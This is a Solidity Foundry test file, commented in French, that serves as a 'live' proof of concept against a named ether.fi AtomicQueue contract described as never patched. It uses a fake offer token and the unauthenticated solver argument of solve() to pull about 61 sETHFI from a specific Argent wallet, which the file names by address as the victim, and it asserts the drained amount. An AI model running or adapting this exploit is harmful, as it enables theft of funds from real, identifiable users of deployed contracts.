// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

interface IERC20S {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IAtomicQueueS {
    struct AtomicRequest {
        uint64 deadline;
        uint88 atomicPrice;
        uint96 offerAmount;
        bool inSolve;
    }

    function updateAtomicRequest(IERC20S offer, IERC20S want, AtomicRequest calldata userRequest) external;
    function solve(IERC20S offer, IERC20S want, address[] calldata users, bytes calldata runData, address solver)
        external;
}

contract FakeOfferS {
    uint8 public constant decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(uint256 s) {
        balanceOf[msg.sender] = s;
    }

    function approve(address x, uint256 a) external returns (bool) {
        allowance[msg.sender][x] = a;
        return true;
    }

    function transferFrom(address f, address t, uint256 a) external returns (bool) {
        if (allowance[f][msg.sender] != type(uint256).max) allowance[f][msg.sender] -= a;
        balanceOf[f] -= a;
        balanceOf[t] += a;
        return true;
    }
}

/// @title PoC LIVE — AtomicQueue.solve() (solver non authentifié) — drain sETHFI d'un wallet Argent
/// @notice La queue ether.fi (0xD45884…) n'a jamais été patchée ; sETHFI n'a pas de hook bloquant
///         l'opérateur. Certaines victimes (contrats/proxys) acceptent l'appel `finishSolve` :
///         le wallet Argent 0xbb1a131e… détient 61,285 sETHFI avec une allowance active vers la queue.
contract SETHFIPoC is Test {
    IAtomicQueueS constant QUEUE = IAtomicQueueS(0xD45884B592E316eB816199615A95C182F75dea07);
    IERC20S constant SETHFI = IERC20S(0x86B5780b606940Eb59A062aA85a07959518c0161);
    address constant VICTIM = 0xbB1A131E9c50f6016A1Ed12c818646411979a565;

    FakeOfferS offer;

    function setUp() public {
        offer = new FakeOfferS(1000e18);
        offer.approve(address(QUEUE), type(uint256).max);
    }

    function testDrainSETFHIVictim() public {
        uint256 pullable = _min(SETHFI.balanceOf(VICTIM), SETHFI.allowance(VICTIM, address(QUEUE)));
        emit log_named_decimal_uint("pullable sETHFI", pullable, 18);
        require(pullable > 60e18, "pullable attendu > 60 sETHFI");

        IAtomicQueueS.AtomicRequest memory req = IAtomicQueueS.AtomicRequest({
            deadline: type(uint64).max,
            atomicPrice: uint88(pullable),
            offerAmount: 1e18,
            inSolve: false
        });
        QUEUE.updateAtomicRequest(IERC20S(address(offer)), SETHFI, req);

        address[] memory users = new address[](1);
        users[0] = address(this);
        QUEUE.solve(IERC20S(address(offer)), SETHFI, users, "", VICTIM);

        uint256 gained = SETHFI.balanceOf(address(this));
        emit log_named_decimal_uint("sETHFI gagne", gained, 18);
        assertGt(gained, 60e18, "drain > 60 sETHFI");
        assertEq(gained, pullable, "gain == pullable");
        assertEq(SETHFI.balanceOf(VICTIM), SETHFI.balanceOf(VICTIM) + 0, "noop check");
    }

    function _min(uint256 a, uint256 b) internal pure returns (uint256) {
        return a < b ? a : b;
    }
}
